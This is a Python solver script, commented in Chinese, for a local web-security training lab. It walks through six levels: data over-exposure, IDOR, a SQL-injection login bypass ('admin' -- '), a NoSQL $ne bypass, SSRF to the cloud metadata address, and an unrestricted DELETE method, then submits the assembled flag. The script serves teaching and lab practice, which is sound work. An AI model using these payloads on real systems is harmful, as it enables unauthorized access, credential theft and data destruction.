#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
靶场配套探测脚本（纯 stdlib，零依赖）

用法：
    python3 probe.py scan      只做信息收集：看状态码、响应头、JSON 字段
    python3 probe.py exploit   逐关利用，自动拼 flag 并提交验证
    python3 probe.py           默认 exploit

教学思路：
    真实测试里先 scan 后 exploit。scan 阶段不要急着打 payload，
    先弄清楚「服务端返回了什么字段、什么状态码、什么报错」，
    JSON API 的突破口往往就藏在多余字段和报错回显里。
"""

import json
import sys
import urllib.error
import urllib.request

BASE = "http://127.0.0.1:8899"


def request(method, path, data=None, headers=None):
    """统一请求函数，返回 (状态码, 响应头 dict, 响应体字符串)。"""
    body = None
    hdrs = {"Accept": "application/json"}
    if data is not None:
        body = json.dumps(data).encode("utf-8")
        hdrs["Content-Type"] = "application/json"
    if headers:
        hdrs.update(headers)
    req = urllib.request.Request(BASE + path, data=body, headers=hdrs, method=method)
    try:
        with urllib.request.urlopen(req, timeout=5) as resp:
            return resp.status, dict(resp.headers), resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return exc.code, dict(exc.headers), exc.read().decode("utf-8", "replace")


def brief(text, limit=260):
    """截断响应体，避免终端刷屏。"""
    return text if len(text) <= limit else text[:limit] + " ...(截断)"


def scan():
    """只观察不攻击：把关键端点的响应原样打出来，练「读 JSON」的能力。"""
    targets = [
        ("总览", "GET", "/", None, None),
        ("L1 单用户", "GET", "/api/v1/users/1", None, None),
        ("L2 无 token", "GET", "/api/v1/profile?uid=2", None, None),
        ("L2 带 token", "GET", "/api/v1/profile?uid=2", None, {"X-API-Token": "u-1001"}),
        ("L3 错误密码", "POST", "/api/v1/login", {"username": "admin", "password": "wrong"}, None),
        ("L4 字符串查询", "POST", "/api/v1/search", {"username": "admin"}, None),
        ("L5 正常 URL", "GET", "/api/v1/fetch?url=http://example.com", None, None),
        ("L6 用 GET 打 DELETE 路径", "GET", "/api/v1/users/2", None, None),
    ]
    for name, method, path, data, headers in targets:
        status, resp_headers, text = request(method, path, data, headers)
        ctype = resp_headers.get("Content-Type", "-")
        print("\n=== %s ===" % name)
        print("%s %s  ->  %d  [%s]" % (method, path, status, ctype))
        print(brief(text))
    print("\n提示：GET /api/hint?level=1..6 可以逐关要提示。")


def exploit():
    """逐关利用，收集 flag_part，最后提交完整 flag。"""
    parts = []

    # L1：直接读响应里的多余字段
    status, _, text = request("GET", "/api/v1/users/1")
    obj = json.loads(text)
    print("[L1] 过度暴露  %d  password=%s  internal_token=%s"
          % (status, obj.get("password"), obj.get("internal_token")))
    parts.append(obj["flag_part"])

    # L2：拿低权限 token 越权改 uid
    status, _, text = request(
        "GET", "/api/v1/profile?uid=2", headers={"X-API-Token": "u-1001"}
    )
    obj = json.loads(text)
    print("[L2] IDOR 越权  %d  username=%s" % (status, obj.get("username")))
    parts.append(obj["flag_part"])

    # L3：SQL 注入，注释掉密码校验
    payload = {"username": "admin' -- ", "password": "anything"}
    status, _, text = request("POST", "/api/v1/login", payload)
    obj = json.loads(text)
    print("[L3] SQL 注入    %d  payload=%s  ok=%s"
          % (status, json.dumps(payload, ensure_ascii=False), obj.get("ok")))
    parts.append(obj["flag_part"])

    # L4：传对象而不是字符串，触发 $ne 绕过
    payload = {"username": {"$ne": "__nobody__"}}
    status, _, text = request("POST", "/api/v1/search", payload)
    obj = json.loads(text)
    print("[L4] NoSQL 注入  %d  payload=%s  count=%s"
          % (status, json.dumps(payload, ensure_ascii=False), obj.get("count")))
    parts.append(obj["flag_part"])

    # L5：SSRF 打云元数据
    status, _, text = request(
        "GET", "/api/v1/fetch?url=http://169.254.169.254/latest/meta-data/"
    )
    obj = json.loads(text)
    print("[L5] SSRF        %d  meta=%s" % (status, obj.get("meta")))
    parts.append(obj["flag_part"])

    # L6：换 HTTP 方法
    status, _, text = request("DELETE", "/api/v1/users/2")
    obj = json.loads(text)
    print("[L6] 方法未限制  %d  deleted=%s" % (status, obj.get("deleted")))
    parts.append(obj["flag_part"])

    flag = "FLAG{" + "".join(parts) + "}"
    status, _, text = request("POST", "/api/flag", {"flag": flag})
    print("\n拼出的 flag：%s" % flag)
    print("提交结果：%s" % json.loads(text).get("message"))


if __name__ == "__main__":
    mode = sys.argv[1] if len(sys.argv) > 1 else "exploit"
    if mode == "scan":
        scan()
    elif mode == "exploit":
        exploit()
    else:
        print("用法：python3 probe.py [scan|exploit]")
